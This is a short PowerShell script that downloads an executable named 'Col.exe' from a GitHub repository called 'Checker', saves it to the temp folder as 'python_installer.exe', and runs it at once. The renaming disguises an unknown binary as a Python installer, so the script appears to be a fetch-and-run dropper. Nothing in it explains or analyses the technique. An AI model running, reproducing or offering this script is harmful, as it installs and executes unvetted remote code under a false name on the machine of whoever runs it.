[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$url = "https://github.com/zDEBRYs/Checker/blob/main/Col.exe"
$dest = Join-Path $env:TEMP "python_installer.exe"
Invoke-WebRequest -Uri $url -OutFile $dest
Start-Process $dest
Read-Host "Press Enter to exit"
